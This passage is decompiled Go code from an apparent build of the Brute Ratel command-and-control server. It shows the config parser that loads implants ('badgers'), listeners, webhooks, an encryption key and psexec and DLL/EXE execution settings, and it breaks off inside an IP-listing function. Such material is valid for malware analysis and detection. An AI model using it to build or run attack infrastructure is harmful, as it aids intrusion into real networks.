        v810 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v964, "request_headers", 15);
        *v810 = v886;
        if ( dword_B89DB0 != 0 )
        {
          v812 = runtime.gcWriteBarrier2();
          v811 = v951;
          *v812 = v951;
          v812[1] = (void *)v810[1];
        }
        else
        {
          v811 = v951;
        }
        v810[1] = v811;
      }
      if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v939, v872)._1 == 0 )
      {
        v813 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v939, v872);
        *v813 = &`RTYPE_map[string]interface {}`;
        if ( dword_B89DB0 != 0 )
        {
          v815 = runtime.gcWriteBarrier2();
          v814 = v964;
          *v815 = (void *)v964;
          v815[1] = (void *)v813[1];
        }
        else
        {
          v814 = v964;
        }
        v813[1] = v814;
      }
      v816 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v939, v872);
      *v816 = &`RTYPE_map[string]interface {}`;
      if ( dword_B89DB0 != 0 )
      {
        v818 = runtime.gcWriteBarrier2();
        v817 = v968;
        *v818 = (void *)v968;
        v818[1] = (void *)v816[1];
      }
      else
      {
        v817 = v968;
      }
      v816[1] = v817;
      v1009 = ($33484C10A0EBE053485FF0C3276BF33D *)runtime.newobject(&RTYPE_$33484C10A0EBE053485FF0C3276BF33D);
      v1009->.F = (uintptr)main.ratel_config_parser.func5;
      if ( dword_B89DB0 != 0 )
      {
        v820 = runtime.gcWriteBarrier1();
        v819 = (void *)v968;
        *v820 = (void *)v968;
      }
      else
      {
        v819 = (void *)v968;
      }
      v1009->.autotmp_534 = v819;
      v1009->.autotmp_535.len = v872;
      if ( dword_B89DB0 != 0 )
        goto LABEL_828;
      v597 = v939;
LABEL_829:
      v1009->.autotmp_535.str = v597;
      runtime.newproc(v1009);
      runtime.mapiternext(v1006);
    }
  }
LABEL_115:
  if ( qword_B59108 != 0 )
    v63 = *(_QWORD *)qword_B59108;
  else
    v63 = 0;
  v1002 = 0;
  v64 = runtime.convT64(v63);
  *(_QWORD *)&v1002 = &RTYPE_int;
  *((_QWORD *)&v1002 + 1) = v64;
  v1028 = fmt.Sprintf("Loaded %d payload configuration(s)", 34, &v1002, 1, 1);
  main.verbosity_logger(v1028._0, v1028._1);
  v1029 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "comm_enc_key", 12);
  if ( v1029._1 != 0 )
  {
    if ( *(RTYPE **)v1029._0 == &RTYPE_string )
    {
      v65 = *(__int64 **)(v1029._0 + 8LL);
      v66 = *v65;
      v67 = v65[1];
    }
    else
    {
      v67 = 0;
      v66 = 0;
    }
    if ( *(RTYPE **)v1029._0 == &RTYPE_string )
    {
      if ( v67 != 0 )
      {
        qword_B59788 = v67;
        if ( dword_B89DB0 != 0 )
        {
          v68 = runtime.gcWriteBarrier2();
          *v68 = (void *)v66;
          v68[1] = (void *)qword_B59780;
        }
        qword_B59780 = v66;
        main.verbosity_logger((__int64)"Using comm-encryption key from config", 37);
      }
      else
      {
        v1002 = 0;
        v69 = runtime.convTstring(qword_B59780, qword_B59788);
        *(_QWORD *)&v1002 = &RTYPE_string;
        *((_QWORD *)&v1002 + 1) = v69;
        v1030 = fmt.Sprintf(
                  "Provided comm-encryption key is empty. Using random comm-encryption key: %s",
                  75,
                  &v1002,
                  1,
                  1);
        main.verbosity_logger(v1030._0, v1030._1);
      }
    }
    else
    {
      v1002 = 0;
      v70 = runtime.convTstring(sCommEncKeyWeij.str, sCommEncKeyWeij.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v70;
      log.Fatalf("Error: 'comm_enc_key' key needs to be a string. Eg: \n%s", 55, &v1002, 1, 1);
    }
  }
  else
  {
    v1002 = 0;
    v71 = runtime.convTstring(qword_B59780, qword_B59788);
    *(_QWORD *)&v1002 = &RTYPE_string;
    *((_QWORD *)&v1002 + 1) = v71;
    v1031 = fmt.Sprintf("Using random comm-encryption key: %s", 36, &v1002, 1, 1);
    main.verbosity_logger(v1031._0, v1031._1);
  }
  v72 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v1001, "root_page", 9);
  if ( *(RTYPE **)v72 == &RTYPE_string )
  {
    v73 = *(_QWORD *)(v72 + 8);
    v74 = *(_QWORD *)(v73 + 8);
    v75 = *(uint8 **)v73;
    sPageNotFound.len = v74;
    if ( dword_B89DB0 != 0 )
    {
      v76 = runtime.gcWriteBarrier2();
      *v76 = v75;
      v76[1] = sPageNotFound.str;
    }
    sPageNotFound.str = v75;
  }
  v77 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v1001, "dns_debug", 9);
  if ( *(RTYPE **)v77 == &RTYPE_bool )
    byte_B89829 = **(_BYTE **)(v77 + 8);
  v78 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v1001, "badgers", 7);
  if ( *(RTYPE **)v78 == &`RTYPE_map[string]interface {}` )
    v79 = *(__int64 **)(v78 + 8);
  else
    v79 = nullptr;
  if ( *(RTYPE **)v78 == &`RTYPE_map[string]interface {}` )
  {
    if ( dword_B89DB0 != 0 )
    {
      v80 = runtime.gcWriteBarrier2();
      *v80 = v79;
      v80[1] = (void *)qword_B590B0;
    }
    qword_B590B0 = (__int64)v79;
    if ( v79 != nullptr )
      v81 = *v79;
    else
      v81 = 0;
    v1002 = 0;
    v82 = runtime.convT64(v81);
    *(_QWORD *)&v1002 = &RTYPE_int;
    *((_QWORD *)&v1002 + 1) = v82;
    v1032 = fmt.Sprintf("Loaded %d badger(s)", 19, &v1002, 1, 1);
    main.verbosity_logger(v1032._0, v1032._1);
  }
  else if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "badgers", 7)._1 != 0 )
  {
    v1002 = 0;
    v83 = runtime.convTstring(sBadgersB0IdO.str, sBadgersB0IdO.len);
    *(_QWORD *)&v1002 = &RTYPE_string;
    *((_QWORD *)&v1002 + 1) = v83;
    log.Fatalf("Error: 'badgers' key needs to be an object. Eg: \n%s", 51, &v1002, 1, 1);
  }
  v1033 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "badger_counter", 14);
  if ( v1033._1 != 0 )
  {
    if ( *(RTYPE **)v1033._0 != &RTYPE_float64 )
      runtime.panicdottypeE(*(_QWORD *)v1033._0, &RTYPE_float64, &`RTYPE_interface {}`);
    qword_B89908 = (__int64)**(double **)(v1033._0 + 8LL);
  }
  else
  {
    if ( qword_B590B0 != 0 )
      v84 = *(_QWORD *)qword_B590B0;
    else
      v84 = 0;
    qword_B89908 = v84;
  }
  v1034 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "badger_graph", 12);
  if ( v1034._1 != 0 )
  {
    if ( *(RTYPE **)v1034._0 == &`RTYPE_map[string]interface {}` )
      v85 = *(_QWORD *)(v1034._0 + 8LL);
    else
      v85 = 0;
    if ( *(RTYPE **)v1034._0 == &`RTYPE_map[string]interface {}` )
    {
      memset(v1006, 0, 96);
      runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v85, v1006);
      while ( v1006[0] != 0 )
      {
        v159 = *(_QWORD *)v1006[0];
        v160 = *(_QWORD *)(v1006[0] + 8LL);
        if ( *(RTYPE **)v1006[1] != &`RTYPE_[]interface {}` )
          runtime.panicdottypeE(*(_QWORD *)v1006[1], &`RTYPE_[]interface {}`, &`RTYPE_interface {}`);
        v871 = *(_QWORD *)(v1006[0] + 8LL);
        v938 = *(_QWORD *)v1006[0];
        v161 = *(__int64 **)(v1006[1] + 8LL);
        v162 = *v161;
        v943 = *v161;
        v163 = v161[1];
        v877 = v163;
        v164 = 0;
        v165 = nullptr;
        v166 = 0;
        v167 = nullptr;
        while ( v164 < v163 )
        {
          v171 = v164;
          v172 = 16 * v164;
          v173 = *(char **)(v162 + v172 + 8);
          if ( *(RTYPE **)(v162 + v172) != &`RTYPE_map[string]interface {}` )
            runtime.panicdottypeE(*(_QWORD *)(v162 + v172), &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
          v167 = (char *)v167 + 1;
          if ( v165 < v167 )
          {
            v1000 = *(char **)(v162 + v172 + 8);
            v930 = v171;
            v174 = runtime.growslice(1, &`RTYPE_map[string]interface {}`);
            v163 = v877;
            v160 = v871;
            v162 = v943;
            v171 = v930;
            v173 = v1000;
            v167 = v175;
            v166 = v174;
            v165 = v176;
            v159 = v938;
          }
          if ( dword_B89DB0 != 0 )
          {
            v177 = v171;
            v178 = runtime.gcWriteBarrier2();
            *v178 = v173;
            v178[1] = *(void **)(v166 + 8LL * (_QWORD)v167 - 8);
            v171 = v177;
          }
          *(_QWORD *)(v166 + 8LL * (_QWORD)v167 - 8) = v173;
          v164 = v171 + 1;
        }
        v875 = v167;
        v942 = (void *)v166;
        v876 = v165;
        v168 = (void **)runtime.mapassign_faststr(
                          &`RTYPE_map[string][]map[string]interface {}`,
                          qword_B59180,
                          v159,
                          v160);
        v168[1] = v875;
        v168[2] = v876;
        if ( dword_B89DB0 != 0 )
        {
          v170 = runtime.gcWriteBarrier2();
          v169 = v942;
          *v170 = v942;
          v170[1] = *v168;
        }
        else
        {
          v169 = v942;
        }
        *v168 = v169;
        runtime.mapiternext(v1006);
      }
    }
    else
    {
      log.Fatalf("Error: 'badger_graph' key is invalid", 36, 0, 0, 0);
    }
  }
  v1035 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "tcp_listeners", 13);
  if ( v1035._1 != 0 )
  {
    if ( *(RTYPE **)v1035._0 == &`RTYPE_map[string]interface {}` )
      v86 = *(_QWORD *)(v1035._0 + 8LL);
    else
      v86 = 0;
    if ( *(RTYPE **)v1035._0 == &`RTYPE_map[string]interface {}` )
    {
      memset(v1006, 0, 96);
      runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v86, v1006);
      while ( v1006[0] != 0 )
      {
        v150 = *(_QWORD *)v1006[1];
        v937 = *(_QWORD *)v1006[0];
        v870 = *(_QWORD *)(v1006[0] + 8LL);
        v151 = main.interface2slice(v150, *(_QWORD *)(v1006[1] + 8LL));
        v882 = v152;
        v884 = v153;
        v949 = v151;
        v154 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]string`, qword_B59078, v937, v870);
        v154[1] = v882;
        v154[2] = v884;
        if ( dword_B89DB0 != 0 )
        {
          v156 = runtime.gcWriteBarrier2();
          v155 = v949;
          *v156 = v949;
          v156[1] = *v154;
        }
        else
        {
          v155 = v949;
        }
        *v154 = v155;
        runtime.mapiternext(v1006);
      }
      if ( qword_B59078 != 0 )
        v157 = *(_QWORD *)qword_B59078;
      else
        v157 = 0;
      v1002 = 0;
      v158 = runtime.convT64(v157);
      *(_QWORD *)&v1002 = &RTYPE_int;
      *((_QWORD *)&v1002 + 1) = v158;
      v1047 = fmt.Sprintf("Loaded %d TCP listener(s)", 25, &v1002, 1, 1);
      main.verbosity_logger(v1047._0, v1047._1);
    }
    else
    {
      v1002 = 0;
      v87 = runtime.convTstring(sTcpListenersB0.str, sTcpListenersB0.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v87;
      log.Fatalf("Error: 'tcp_listeners' key needs to be an object. Eg: \n%s", 57, &v1002, 1, 1);
    }
  }
  v1036 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "user_activity", 13);
  if ( v1036._1 != 0 )
  {
    if ( *(RTYPE **)v1036._0 == &`RTYPE_map[string]interface {}` )
      v88 = *(_QWORD *)(v1036._0 + 8LL);
    else
      v88 = 0;
    if ( *(RTYPE **)v1036._0 == &`RTYPE_map[string]interface {}` )
    {
      memset(v1006, 0, 96);
      runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v88, v1006);
      while ( v1006[0] != 0 )
      {
        v867 = *(RTYPE **)v1006[1];
        v936 = *(_QWORD *)v1006[0];
        v869 = *(_QWORD *)(v1006[0] + 8LL);
        v932 = *(_QWORD *)(v1006[1] + 8LL);
        v139 = runtime.makemap_small(v932);
        if ( v867 != &`RTYPE_map[string]interface {}` )
          runtime.panicdottypeE(v867, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
        v948 = (void *)v139;
        memset(v1005, 0, sizeof(v1005));
        runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v932, v1005);
        v140 = v948;
        while ( v1005[0] != 0 )
        {
          if ( *(RTYPE **)v1005[1] != &`RTYPE_[]interface {}` )
            runtime.panicdottypeE(*(_QWORD *)v1005[1], &`RTYPE_[]interface {}`, &`RTYPE_interface {}`);
          v144 = *(void ***)(v1005[1] + 8LL);
          v145 = *(_QWORD *)v1005[0];
          v146 = *(_QWORD *)(v1005[0] + 8LL);
          v930 = (__int64)v144[1];
          v927 = v144[2];
          v997 = *v144;
          v147 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v140, v145, v146);
          v147[1] = (void *)v930;
          v147[2] = v927;
          if ( dword_B89DB0 != 0 )
          {
            v149 = runtime.gcWriteBarrier2();
            v148 = v997;
            *v149 = v997;
            v149[1] = *v147;
          }
          else
          {
            v148 = v997;
          }
          *v147 = v148;
          runtime.mapiternext(v1005);
          v140 = v948;
        }
        v141 = (void **)runtime.mapassign_faststr(
                          &`RTYPE_map[string]map[string][]interface {}`,
                          qword_B590F0,
                          v936,
                          v869);
        if ( dword_B89DB0 != 0 )
        {
          v143 = runtime.gcWriteBarrier2();
          v142 = v948;
          *v143 = v948;
          v143[1] = *v141;
        }
        else
        {
          v142 = v948;
        }
        *v141 = v142;
        runtime.mapiternext(v1006);
      }
    }
    else
    {
      log.Fatalf("Error: 'user_activity' key is invalid", 37, 0, 0, 0);
    }
  }
  v1037 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "register_dll", 12);
  if ( v1037._1 != 0 )
  {
    if ( *(RTYPE **)v1037._0 == &`RTYPE_map[string]interface {}` )
      v89 = *(_QWORD *)(v1037._0 + 8LL);
    else
      v89 = 0;
    if ( *(RTYPE **)v1037._0 == &`RTYPE_map[string]interface {}` )
    {
      main.register_rdll_commands(v89);
    }
    else
    {
      v1002 = 0;
      v90 = runtime.convTstring(sRegisterDllReg.str, sRegisterDllReg.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v90;
      log.Fatalf("Error: 'register_dll' key needs to be an object. Eg: \n%s", 56, &v1002, 1, 1);
    }
  }
  v1038 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "register_exe", 12);
  if ( v1038._1 != 0 )
  {
    if ( *(RTYPE **)v1038._0 == &`RTYPE_map[string]interface {}` )
      v91 = *(_QWORD *)(v1038._0 + 8LL);
    else
      v91 = 0;
    if ( *(RTYPE **)v1038._0 == &`RTYPE_map[string]interface {}` )
    {
      main.register_exe_commands(v91);
    }
    else
    {
      v1002 = 0;
      v92 = runtime.convTstring(sRegisterExeReg.str, sRegisterExeReg.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v92;
      log.Fatalf("Error: 'register_exe' key needs to be an object. Eg: \n%s", 56, &v1002, 1, 1);
    }
  }
  v1039 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "register_pe", 11);
  if ( v1039._1 != 0 )
  {
    if ( *(RTYPE **)v1039._0 == &`RTYPE_map[string]interface {}` )
      v93 = *(_QWORD *)(v1039._0 + 8LL);
    else
      v93 = 0;
    if ( *(RTYPE **)v1039._0 == &`RTYPE_map[string]interface {}` )
    {
      main.register_pe_commands(v93);
    }
    else
    {
      v1002 = 0;
      v94 = runtime.convTstring(sRegisterPeRegi.str, sRegisterPeRegi.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v94;
      log.Fatalf("Error: 'register_pe' key needs to be an object. Eg: \n%s", 55, &v1002, 1, 1);
    }
  }
  v1040 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "register_pe_inline", 18);
  if ( v1040._1 != 0 )
  {
    if ( *(RTYPE **)v1040._0 == &`RTYPE_map[string]interface {}` )
      v95 = *(_QWORD *)(v1040._0 + 8LL);
    else
      v95 = 0;
    if ( *(RTYPE **)v1040._0 == &`RTYPE_map[string]interface {}` )
    {
      main.register_pe_inline_commands(v95);
    }
    else
    {
      v1002 = 0;
      v96 = runtime.convTstring(sRegisterPeInli_7.str, sRegisterPeInli_7.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v96;
      log.Fatalf("Error: 'register_pe_inline' key needs to be an object. Eg: \n%s", 62, &v1002, 1, 1);
    }
  }
  v1041 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "register_obj", 12);
  if ( v1041._1 != 0 )
  {
    if ( *(RTYPE **)v1041._0 == &`RTYPE_map[string]interface {}` )
      v97 = *(_QWORD *)(v1041._0 + 8LL);
    else
      v97 = 0;
    if ( *(RTYPE **)v1041._0 == &`RTYPE_map[string]interface {}` )
    {
      main.register_obj_commands(v97);
    }
    else
    {
      v1002 = 0;
      v98 = runtime.convTstring(sRegisterObjReg.str, sRegisterObjReg.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v98;
      log.Fatalf("Error: 'register_obj' key needs to be an object. Eg: \n%s", 56, &v1002, 1, 1);
    }
  }
  v1042 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "register_psexec", 15);
  if ( v1042._1 != 0 )
  {
    if ( *(RTYPE **)v1042._0 == &`RTYPE_map[string]interface {}` )
      main.register_psexec(*(_QWORD *)(v1042._0 + 8LL));
    else
      log.Fatalf("Error: 'register_psexec' key needs to be an object", 50, 0, 0, 0);
  }
  v1043 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "psexec_config", 13);
  if ( v1043._1 != 0 )
  {
    if ( *(RTYPE **)v1043._0 == &`RTYPE_map[string]interface {}` )
      v99 = *(_QWORD *)(v1043._0 + 8LL);
    else
      v99 = 0;
    if ( *(RTYPE **)v1043._0 == &`RTYPE_map[string]interface {}` )
    {
      v954 = v99;
      v100 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v99, "psexec_svc_name", 15);
      v929 = *(RTYPE **)v100;
      if ( v929 == &RTYPE_string )
      {
        v101 = *(uint8 ***)(v100 + 8);
        v102 = *v101;
        v103 = (__int64)v101[1];
      }
      else
      {
        v102 = nullptr;
        v103 = 0;
      }
      v953 = v102;
      v888 = v103;
      v104 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v954, "psexec_svc_desc", 15);
      if ( *(RTYPE **)v104 == &RTYPE_string )
      {
        v105 = *(_QWORD *)(v104 + 8);
        v106 = *(uint8 **)v105;
        v107 = *(_QWORD *)(v105 + 8);
        v108 = v929 == &RTYPE_string;
      }
      else
      {
        v108 = v929 == &RTYPE_string;
        v106 = nullptr;
        v107 = 0;
      }
      if ( v108 && *(RTYPE **)v104 == &RTYPE_string )
      {
        sTransactionbro.len = v888;
        if ( dword_B89DB0 != 0 )
        {
          v110 = runtime.gcWriteBarrier2();
          v109 = v953;
          *v110 = v953;
          v110[1] = sTransactionbro.str;
        }
        else
        {
          v109 = v953;
        }
        sTransactionbro.str = v109;
        sManagesUnivers.len = v107;
        if ( dword_B89DB0 != 0 )
        {
          v111 = runtime.gcWriteBarrier2();
          *v111 = v106;
          v111[1] = sManagesUnivers.str;
        }
        sManagesUnivers.str = v106;
      }
      else
      {
        v1002 = 0;
        v112 = runtime.convTstring(sPsexecConfigTh.str, sPsexecConfigTh.len);
        *(_QWORD *)&v1002 = &RTYPE_string;
        *((_QWORD *)&v1002 + 1) = v112;
        log.Fatalf("Error: 'psexec_svc_name' or 'psexec_svc_desc' is missing. Eg: \n%s", 65, &v1002, 1, 1);
      }
    }
    else
    {
      v1002 = 0;
      v113 = runtime.convTstring(sPsexecConfigTh.str, sPsexecConfigTh.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v113;
      log.Fatalf("Error: 'psexec_config' key needs to be an object. Eg: \n%s", 57, &v1002, 1, 1);
    }
  }
  v1044 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "terminal_meta", 13);
  if ( v1044._1 != 0 )
  {
    if ( *(RTYPE **)v1044._0 != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(*(_QWORD *)v1044._0, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    v114 = *(_QWORD *)(v1044._0 + 8LL);
    if ( dword_B89DB0 != 0 )
    {
      v115 = runtime.gcWriteBarrier2();
      *v115 = (void *)v114;
      v115[1] = (void *)qword_B590C8;
    }
    qword_B590C8 = v114;
  }
  v1045 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "webhook_listener", 16);
  result = v1045._0;
  if ( v1045._1 != 0 )
  {
    if ( *(RTYPE **)v1045._0 != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(*(_QWORD *)v1045._0, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    v116 = *(_QWORD *)(v1045._0 + 8LL);
    memset(v1006, 0, 96);
    result = runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v116, v1006);
    while ( v1006[0] != 0 )
    {
      v935 = *(_QWORD *)v1006[0];
      v868 = *(_QWORD *)(v1006[0] + 8LL);
      v931 = *(_QWORD *)(v1006[1] + 8LL);
      v866 = *(RTYPE **)v1006[1];
      if ( *(RTYPE **)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v935, v868) == &`RTYPE_map[string]interface {}` )
      {
        if ( v866 != &`RTYPE_map[string]interface {}` )
          runtime.panicdottypeE(v866, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
        v117 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v931, "badger_init", 11);
        v929 = *(RTYPE **)v117;
        if ( v929 == &RTYPE_bool )
          v118 = **(_BYTE **)(v117 + 8);
        else
          v118 = 0;
        v857 = v118;
        v119 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v931, "badger_log", 10);
        v928 = *(RTYPE **)v119;
        if ( v928 == &RTYPE_bool )
          v120 = **(_BYTE **)(v119 + 8);
        else
          v120 = 0;
        v856 = v120;
        v121 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v931, "webhook_host", 12);
        if ( *(RTYPE **)v121 == &RTYPE_string )
        {
          v122 = *(__int64 **)(v121 + 8);
          v123 = *v122;
          v124 = v122[1];
          v125 = v929 == &RTYPE_bool;
        }
        else
        {
          v125 = v929 == &RTYPE_bool;
          v124 = 0;
          v123 = 0;
        }
        if ( v125 && v928 == &RTYPE_bool && *(RTYPE **)v121 == &RTYPE_string )
        {
          v881 = v124;
          v947 = v123;
          v999 = runtime.makemap_small(v121);
          v126 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v999, "badger_init", 11);
          *v126 = &RTYPE_bool;
          v1000 = (char *)&unk_B2D6C0 + 8 * v856;
          if ( dword_B89DB0 != 0 )
          {
            v127 = (void *)v126[1];
            *runtime.gcWriteBarrier1() = v127;
          }
          v126[1] = (char *)&unk_B2D6C0 + 8 * v857;
          v128 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v999, "badger_log", 10);
          *v128 = &RTYPE_bool;
          if ( dword_B89DB0 != 0 )
          {
            v129 = (void *)v128[1];
            *runtime.gcWriteBarrier1() = v129;
          }
          v128[1] = v1000;
          v998 = runtime.convTstring(v947, v881);
          v130 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v999, "webhook_host", 12);
          *v130 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v132 = runtime.gcWriteBarrier2();
            v131 = v998;
            *v132 = (void *)v998;
            v132[1] = (void *)v130[1];
          }
          else
          {
            v131 = v998;
          }
          v130[1] = v131;
          v133 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B590F8, v935, v868);
          *v133 = &`RTYPE_map[string]interface {}`;
          if ( dword_B89DB0 != 0 )
          {
            v135 = runtime.gcWriteBarrier2();
            v134 = v999;
            *v135 = (void *)v999;
            v135[1] = (void *)v133[1];
          }
          else
          {
            v134 = v999;
          }
          v133[1] = v134;
          if ( v857 != 0 || v856 != 0 )
          {
            v1003 = 0;
            v1004 = 0;
            v136 = runtime.convTstring(v935, v868);
            *(_QWORD *)&v1003 = &RTYPE_string;
            *((_QWORD *)&v1003 + 1) = v136;
            v137 = runtime.convTstring(v947, v881);
            *(_QWORD *)&v1004 = &RTYPE_string;
            *((_QWORD *)&v1004 + 1) = v137;
            v1046 = fmt.Sprintf("Enabled webhook '%s' => %s from config file", 43, &v1003, 2, 2);
            main.verbosity_logger(v1046._0, v1046._1);
          }
        }
        else
        {
          v1002 = 0;
          v138 = runtime.convTstring(sWebhookListene_0.str, sWebhookListene_0.len);
          *(_QWORD *)&v1002 = &RTYPE_string;
          *((_QWORD *)&v1002 + 1) = v138;
          log.Fatalf("Error: missing value in 'webhook_listener'. Eg: \n%s", 51, &v1002, 1, 1);
        }
      }
      result = runtime.mapiternext(v1006);
    }
  }
  return result;
}


/* ---- main.ratel_config_parser.func1  @ ./brute_ratel.go:543  ---- */
// main.ratel_config_parser.func1
__int64 __golang main.ratel_config_parser.func1(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"User-Agent validation for listeners enabled", 43);
}


/* ---- main.ratel_config_parser.func2  @ ./brute_ratel.go:545  ---- */
// main.ratel_config_parser.func2
__int64 __golang main.ratel_config_parser.func2(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"User-Agent validation for listeners disabled", 44);
}


/* ---- main.ratel_config_parser.func3  @ ./brute_ratel.go:550  ---- */


/* ---- main.ratel_config_parser.func4  @ ./brute_ratel.go:961  ---- */


/* ---- main.ratel_config_parser.func5  @ ./brute_ratel.go:1084  ---- */


/* ---- main.get_local_ips  @ ./brute_ratel.go:1253  ---- */
// main.get_local_ips
RTYPE ***__golang main.get_local_ips(__int64 a1)
{
  __int64 v1; // r14
  __int64 i; // rcx
  __int64 j; // rcx
  RTYPE **v4; // rdx
  RTYPE **v5; // rsi
  uint8 *v6; // rdx
  signed __int64 v7; // r8
  signed __int64 v8; // rsi
  signed __int64 v9; // r9
  __int64 k; // r8
  __int64 v11; // rdx
  __int64 v12; // rsi
  __int64 v13; // rax
  __int64 v14; // rbx
  __int64 v15; // rcx
  void **v16; // r11
  __int64 v17; // rdx
  void **v18; // r11
  uint8 *str; // rax
  __int64 len; // rbx
  RTYPE ***result; // rax
  __int64 v22; // rbx
  __int64 v23; // rbx
  __int64 v24; // [rsp+18h] [rbp-70h]
  __int64 v25; // [rsp+20h] [rbp-68h]
  RTYPE ***v26; // [rsp+30h] [rbp-58h]
  RTYPE ***v27; // [rsp+38h] [rbp-50h]
  _QWORD v28[6]; // [rsp+40h] [rbp-48h] BYREF
  __int128 v29; // [rsp+70h] [rbp-18h]
  string v30; // 0:kr00_16.16
  _4__QWORDs v31; // 0:kr20_32.32
  _4__QWORDs v32; // 0:kr40_32.32
  net.IP v33; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)v28 <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v31 = net.Interfaces();
  result = (RTYPE ***)v31._0;
  v22 = v31._1;
  if ( v31._3 == 0 )
  {
    for ( i = 0; v22 > i; ++i )
    {
      qmemcpy(v28, result, sizeof(v28));
      v29 = *((_OWORD *)result + 3);
      if ( (BYTE8(v29) & 1) != 0 )
      {
        v25 = i;
        v27 = result;
        v32 = `net.(*Interface).Addrs`(v28);
        result = (RTYPE ***)v32._0;
        v23 = v32._1;
        if ( v32._3 != 0 )
          return result;
        for ( j = 0; v23 > j; ++j )
        {
          v4 = *result;
          if ( *result != nullptr )
          {
            v5 = result[1];
            if ( v4 == `go.itab.*net.IPNet,*net.Addr` )
            {
              v6 = (uint8 *)*v5;
              v7 = (signed __int64)v5[1];
              v8 = (signed __int64)v5[2];
            }
            else if ( v4 == `go.itab.*net.IPAddr,*net.Addr` )
            {
              v6 = (uint8 *)*v5;
              v9 = (signed __int64)v5[1];
              v8 = (signed __int64)v5[2];
              v7 = v9;
            }
            else
            {
              v6 = nullptr;
              v7 = 0;
              v8 = 0;
            }
          }
          else
          {
            v6 = nullptr;
            v7 = 0;
            v8 = 0;
          }
          if ( v6 != nullptr )
          {
            if ( v7 != 4 )
            {
              if ( v7 != 16 )
